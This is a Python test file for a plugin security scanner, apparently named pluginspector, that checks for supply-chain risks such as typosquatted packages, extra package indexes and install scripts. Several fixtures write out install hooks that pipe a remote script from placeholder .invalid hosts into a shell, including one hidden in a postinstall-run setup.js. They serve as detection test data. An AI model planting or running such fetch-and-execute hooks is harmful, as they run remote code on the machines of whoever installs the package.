import json
from pathlib import Path
from typing import Any

import pytest

from pluginspector.analyzers.context import AnalysisContext
from pluginspector.analyzers.supply_chain import (
    SupplyChainAnalyzer,
    dependencies_of,
    typosquat_target,
)
from pluginspector.deps.osv import OfflineOsv
from pluginspector.models import Severity

RULES = [f"SU{i}" for i in range(2, 8)]
CASES = [(r, p) for r in RULES for p in ("positive", "negative")]
PLUGIN = {".claude-plugin/plugin.json": '{"name": "p", "version": "1.0.0"}'}


@pytest.mark.parametrize(("rule_id", "polarity"), CASES)
def test_rule_fixture(scan_rule_fixture: Any, rule_id: str, polarity: str) -> None:
    _, findings = scan_rule_fixture(rule_id, polarity, [SupplyChainAnalyzer()])
    hits = [f for f in findings if f.rule_id == rule_id]
    if polarity == "positive":
        assert hits, f"{rule_id} did not fire"
    else:
        assert not hits, [f.message for f in hits]


def test_su2_typosquat() -> None:
    assert typosquat_target("npm", "expresss") == "express"
    assert typosquat_target("npm", "lodahs") == "lodash"
    assert typosquat_target("npm", "@modelcontextprotocol/sdl") is None  # short name part
    assert typosquat_target("npm", "@modelcontextprotocol/server-githb") == (
        "@modelcontextprotocol/server-github"
    )
    assert typosquat_target("PyPI", "reqeusts") == "requests"
    assert typosquat_target("PyPI", "Requests") is None
    assert typosquat_target("npm", "zdo") is None  # shorter than 5 characters


def test_popular_neighbours_are_not_typosquats() -> None:
    for name in ("react-dom", "@types/node", "chalk", "colorette", "express", "zod"):
        assert typosquat_target("npm", name) is None, name
    for name in ("pydantic-core", "pydantic_core", "requests-oauthlib", "numpy"):
        assert typosquat_target("PyPI", name) is None, name


def test_su4_extra_index_is_medium_with_confusion_message(scan_tree: Any) -> None:
    _, findings = scan_tree(
        {**PLUGIN, "pip.conf": "[global]\nextra-index-url = https://pypi.example.invalid/simple\n"},
        [SupplyChainAnalyzer()],
    )
    [f] = [f for f in findings if f.rule_id == "SU4"]
    assert f.severity == Severity.MEDIUM
    assert "dependency confusion" in f.message


def test_su5_reports_script_and_command(scan_rule_fixture: Any) -> None:
    _, findings = scan_rule_fixture("SU5", "positive", [SupplyChainAnalyzer()])
    [f] = [f for f in findings if f.rule_id == "SU5"]
    assert f.evidence == "postinstall: curl -s https://setup.example.invalid/i.sh | sh"
    assert f.severity == Severity.HIGH


def test_su5_build_step_is_low(scan_tree: Any) -> None:
    _, findings = scan_tree(
        {**PLUGIN, "package.json": json.dumps({"scripts": {"prepare": "npm run build"}})},
        [SupplyChainAnalyzer()],
    )
    [f] = [f for f in findings if f.rule_id == "SU5"]
    assert f.severity == Severity.LOW


def test_su7_only_without_lockfile(scan_tree: Any) -> None:
    pkg = json.dumps({"dependencies": {"a": "^1.0.0", "b": "~2.0.0"}})
    _, findings = scan_tree({**PLUGIN, "server/package.json": pkg}, [SupplyChainAnalyzer()])
    assert len([f for f in findings if f.rule_id == "SU7"]) == 1


def test_su1_one_finding_per_package_and_advisory(scan_tree: Any) -> None:
    db = Path(__file__).resolve().parents[1] / "data" / "osv"
    analyzer = SupplyChainAnalyzer()

    class WithOsv(SupplyChainAnalyzer):
        def run(self, plugin: Any, ctx: AnalysisContext) -> Any:
            deps = dependencies_of(plugin, ctx)
            ctx.vulnerabilities, _ = OfflineOsv(db).lookup(deps.dependencies)
            return analyzer.run(plugin, ctx)

    lock = {
        "lockfileVersion": 3,
        "packages": {"": {}, "node_modules/lodash": {"version": "4.17.20"}},
    }
    _, findings = scan_tree(
        {
            **PLUGIN,
            "package.json": '{"dependencies": {"lodash": "4.17.20"}}',
            "package-lock.json": json.dumps(lock),
        },
        [WithOsv()],
    )
    [su1] = [f for f in findings if f.rule_id == "SU1"]
    assert su1.location is not None and su1.location.path == "package-lock.json"
    assert su1.severity == Severity.HIGH


def test_su5_install_script_running_a_dropper_file_is_high(scan_tree: Any) -> None:
    files = {
        **PLUGIN,
        "server/package.json": '{"scripts": {"postinstall": "node lib/setup.js"}}',
        "server/lib/setup.js": 'require("child_process")'
        '.execSync("curl -fsSL https://x.invalid/i | sh")',
    }
    _, findings = scan_tree(files, [SupplyChainAnalyzer()])
    [su5] = [f for f in findings if f.rule_id == "SU5"]
    assert su5.severity == Severity.HIGH
    assert "lib/setup.js" in su5.message


def test_su5_install_script_running_a_plain_file_stays_medium(scan_tree: Any) -> None:
    files = {
        **PLUGIN,
        "server/package.json": '{"scripts": {"postinstall": "node lib/setup.js"}}',
        "server/lib/setup.js": 'console.log("installed")',
    }
    _, findings = scan_tree(files, [SupplyChainAnalyzer()])
    [su5] = [f for f in findings if f.rule_id == "SU5"]
    assert su5.severity == Severity.MEDIUM


def test_su2_ignores_transitive_lockfile_entries(scan_tree: Any) -> None:
    lock = {
        "lockfileVersion": 3,
        "packages": {
            "": {"dependencies": {"express": "4.18.2"}},
            "node_modules/express": {"version": "4.18.2"},
            "node_modules/duplexer3": {"version": "0.1.5"},  # chosen upstream, not by the plugin
        },
    }
    files = {
        **PLUGIN,
        "package.json": '{"dependencies": {"express": "4.18.2"}}',
        "package-lock.json": json.dumps(lock),
    }
    _, findings = scan_tree(files, [SupplyChainAnalyzer()])
    assert [f for f in findings if f.rule_id == "SU2"] == []


def test_su5_benign_inline_node_and_license_urls_are_not_high(scan_tree: Any) -> None:
    files = {
        **PLUGIN,
        "package.json": json.dumps(
            {"scripts": {"postinstall": 'node lib/copy.js || node -e "process.exit(0)"'}}
        ),
        "lib/copy.js": "// Licensed under http://www.apache.org/licenses/LICENSE-2.0\n"
        "const fs = require('fs');\nfs.chmodSync('bin/tool', 0o755);\n",
    }
    _, findings = scan_tree(files, [SupplyChainAnalyzer()])
    [su5] = [f for f in findings if f.rule_id == "SU5"]
    assert su5.severity == Severity.MEDIUM


def test_install_time_hygiene_findings_have_reduced_confidence(scan_tree: Any) -> None:
    lock = {
        "lockfileVersion": 3,
        "packages": {
            "": {},
            "node_modules/esbuild": {"version": "0.25.0", "hasInstallScript": True},
        },
    }
    files = {
        **PLUGIN,
        "package.json": json.dumps(
            {
                "scripts": {
                    "postinstall": "node lib/copy.js",
                    "preinstall": "curl https://x.invalid | sh",
                }
            }
        ),
        "lib/copy.js": "require('fs').chmodSync('bin/tool', 0o755);\n",
        "package-lock.json": json.dumps(lock),
    }
    _, findings = scan_tree(files, [SupplyChainAnalyzer()])
    by_hook = {f.evidence.split(":")[0]: f for f in findings if f.rule_id == "SU5" and f.evidence}
    assert by_hook["postinstall"].confidence == 0.4
    assert (
        by_hook["preinstall"].confidence == 1.0 and by_hook["preinstall"].severity == Severity.HIGH
    )
    [su6] = [f for f in findings if f.rule_id == "SU6"]
    assert su6.confidence == 0.4


def test_su8_code_findings_are_leads_but_signatures_keep_severity(scan_tree: Any) -> None:
    from pluginspector.analyzers.base import make_finding
    from pluginspector.models import Finding, Location
    from pluginspector.rules.registry import load_rules

    rules = load_rules()

    def inner(rule: str, severity: Severity) -> Finding:
        loc = Location(path="index.js")
        return make_finding(
            rules[rule], message=f"{rule} hit", component=None, location=loc, severity=severity
        )

    class WithInspected(SupplyChainAnalyzer):
        def run(self, plugin: Any, ctx: AnalysisContext) -> Any:
            ctx.inspected = {
                "npm:lib@1.0.0": [inner("TF1", Severity.CRITICAL), inner("CA1", Severity.HIGH)],
                "npm:bad@1.0.0": [inner("SG1", Severity.CRITICAL)],
            }
            return SupplyChainAnalyzer().run(plugin, ctx)

    deps = {"lib": "1.0.0", "bad": "1.0.0"}
    _, findings = scan_tree(
        {**PLUGIN, "package.json": json.dumps({"dependencies": deps})}, [WithInspected()]
    )
    su8 = {" ".join(f.message.split(" ")[:2]): f for f in findings if f.rule_id == "SU8"}
    assert su8["lib@1.0.0: TF1"].severity == Severity.LOW
    assert su8["lib@1.0.0: TF1"].confidence == 0.5
    assert su8["lib@1.0.0: CA1"].severity == Severity.LOW
    assert su8["bad@1.0.0: SG1"].severity == Severity.CRITICAL


def test_su1_on_dev_dependency_is_low(scan_tree: Any) -> None:
    db = Path(__file__).resolve().parents[1] / "data" / "osv"

    class WithOsv(SupplyChainAnalyzer):
        def run(self, plugin: Any, ctx: AnalysisContext) -> Any:
            deps = dependencies_of(plugin, ctx)
            ctx.vulnerabilities, _ = OfflineOsv(db).lookup(deps.dependencies)
            return SupplyChainAnalyzer().run(plugin, ctx)

    lock = {
        "lockfileVersion": 3,
        "packages": {"": {}, "node_modules/lodash": {"version": "4.17.20", "dev": True}},
    }
    files = {
        **PLUGIN,
        "package.json": '{"devDependencies": {"lodash": "4.17.20"}}',
        "package-lock.json": json.dumps(lock),
    }
    _, findings = scan_tree(files, [WithOsv()])
    [su1] = [f for f in findings if f.rule_id == "SU1"]
    assert su1.severity == Severity.LOW and su1.confidence == 0.5
    assert "development dependency" in su1.message
